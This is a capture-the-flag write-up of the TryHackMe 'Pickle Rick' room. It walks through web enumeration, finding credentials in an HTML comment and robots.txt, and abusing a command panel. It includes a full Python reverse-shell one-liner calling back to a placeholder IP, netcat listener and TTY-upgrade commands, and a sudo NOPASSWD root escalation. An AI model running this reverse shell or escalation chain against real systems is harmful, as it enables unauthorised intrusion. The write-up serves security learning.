# TryHackMe: Pickle Rick

## Overview

Pickle Rick is a beginner Linux and web-exploitation room. The objective is to help Rick recover three ingredients by locating information on the web server, obtaining command execution, gaining a shell, and investigating the target filesystem.

This write-up follows the steps I actually performed during my room session. Commands and findings are based on my notes and terminal logs. Where a screenshot was not captured for a step, I describe the action without inventing terminal output.

## 1. Initial enumeration

I started by scanning the target with Nmap:

```bash
nmap -sC -sV -O -T4 TARGET_IP
```

The target was reachable, and the scan identified two open TCP ports:

| Port | Service | Version / information |
|---|---|---|
| 22/tcp | SSH | OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 |
| 80/tcp | HTTP | Apache httpd 2.4.41 (Ubuntu) |

The HTTP title was `Rick is sup4r cool`. Since port 80 was open, I moved to the website in Firefox.

## 2. Inspecting the website source

The homepage contained the room's Rick-themed message. I opened Firefox Developer Tools and inspected the page's HTML. An HTML comment contained the username:

```html
<!--Note to self, remember username! Username: R1ckRul3s-->
```

This gave me the username `R1ckRul3s`. I still needed the password, so I moved on to web-content discovery.

## 3. Web-content discovery with FFUF

I used FFUF with the SecLists common web-content wordlist and checked for common extensions:

```bash
ffuf -u http://TARGET_IP/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -mc 200 -t 100 -e .html,.php,.txt
```

The scan found these paths with HTTP 200 responses:

```text
index.html
login.php
robots.txt
```

I opened `robots.txt` in Firefox. It contained the password. The password is redacted in this public repository copy.

At this point, I had both pieces of login information: the username from the HTML comment and the password from `robots.txt`.

## 4. Logging into the Rick Portal

I browsed to the discovered `login.php` page and signed in with the username and password. After logging in, I reached the Rick Portal. Its navigation included a **Commands** section with a Command Panel.

Before attempting the reverse shell, I tested command execution directly in the Command Panel by entering:

```bash
whoami
```

I did this first to identify which Linux account the web application was using to execute commands. This was an initial check from the browser-based panel, before I had an interactive shell. After testing `whoami`, I moved on to establishing a reverse-shell connection so I could interact with the target from my own terminal.

## 5. Getting a reverse shell

I started a Netcat listener on my own machine, listening on port 8001:

```bash
nc -lvnp 8001
```

Then I submitted this Python reverse-shell command through the portal's Command Panel. I replaced the callback address with my own machine's reachable IP address:

```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("YOUR_TUN0_IP",8001));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/sh")'
```

The listener received a connection from the target. I checked the account and listed the current directory:

```bash
id
ls
```

The shell was running as `www-data`:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The web directory contained the first ingredient file, `Sup3rS3cretPickl3Ingred.txt`, along with `clue.txt` and the web application files.

## 6. First ingredient

I read the ingredient file directly from the current directory:

```bash
cat Sup3rS3cretPickl3Ingred.txt
```

The ingredient value is intentionally redacted in this public write-up:

```text
flag{hidden}
```

## 7. Improving the reverse-shell interaction

The initial shell worked, but I attempted to improve terminal interaction. First, I ran:

```bash
SHELL=/bin/bash script -q /dev/null
```

Then I tried to spawn Bash through Python:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

That command did not work because the target did not have a `python` command available; the system suggested `python3` instead. I pressed `Ctrl + Z` to suspend the foreground Netcat session on my local terminal, then ran:

```bash
stty raw -echo && fg
```

This restored the foreground session with raw terminal input enabled, making the shell easier to interact with. The command and its output are preserved in my original `ttyupgrade.txt` notes.

## 8. Finding the second ingredient

I read the clue file:

```bash
cat clue.txt
```

It said:

```text
Look around the file system for the other ingredient.
```

I followed the clue by exploring the filesystem. From `/var/www/html`, I moved up through the directory tree and then checked `/home`:

```bash
cd ..
cd ..
cd home
ls
```

The `/home` directory contained `rick` and `ubuntu`. I entered Rick's home directory:

```bash
cd rick
ls
```

There was a file named `second ingredients`. Because the filename contained a space, I surrounded it with quotes when reading it:

```bash
cat "second ingredients"
```

The second ingredient value is redacted:

```text
flag{hidden}
```

During this exploration I also made two harmless command/path mistakes that are present in my terminal log: I tried `la -la` instead of `ls -la`, and later typed `ubintu` instead of `ubuntu`. Neither changed the attack path.

## 9. Local privilege-enumeration checks

After finding the second ingredient, I continued enumerating the system. I checked the identity of the current account:

```bash
id
whoami
```

The shell was still running as `www-data`.

I also searched for a file matching the phrase `final ingredient`:

```bash
find / -name *"final ingredient"* 2>/dev/null
```

Then I checked for SUID files:

```bash
find / -perm 4000 2>/dev/null
find / -type f -perm -4000 2>/dev/null
```

The SUID search returned standard system binaries and helpers, including `sudo`. I then checked the sudo permissions assigned to `www-data`:

```bash
sudo -l
```

The important part of the output was:

```text
User www-data may run the following commands on ip-10-146-168-185:
    (ALL) NOPASSWD: ALL
```

This means `www-data` was permitted to run any command as any user, including root, without being prompted for a password. This was the privilege-escalation path; I did not need to exploit a kernel vulnerability or crack another password.

## 10. Root access and the third ingredient

I first mistyped the command as `sudo i`, which returned an error because `i` was interpreted as a command. I corrected it and started a root login shell:

```bash
sudo -i
```

The prompt changed to `root`, confirming that the privilege change succeeded. I listed the root directory and read the third ingredient:

```bash
ls
cat 3rd.txt
```

The third ingredient value is redacted:

```text
flag{hidden}
```

## 11. What I learned

- **Source-code inspection:** Browser Developer Tools can expose useful information left in HTML comments.
- **Content discovery:** FFUF can identify common web paths that are not linked from the homepage.
- **Information disclosure:** A password stored in `robots.txt` is exposed to anyone who requests that file.
- **Command execution:** The portal's Command Panel accepted operating-system commands, which I used to establish a reverse shell.
- **Shell handling:** `Ctrl + Z` followed by `stty raw -echo && fg` helped restore interactive terminal control for the Netcat session.
- **Linux enumeration:** Reading the clue and exploring `/home` led to the second ingredient.
- **Sudo misconfiguration:** `NOPASSWD: ALL` granted `www-data` unrestricted sudo access, allowing a direct switch to root with `sudo -i`.

## Notes

Ingredient values and the reverse-shell callback address are redacted or replaced with placeholders in this public copy. The original screenshots and terminal logs remain in the local evidence package used to prepare this write-up.
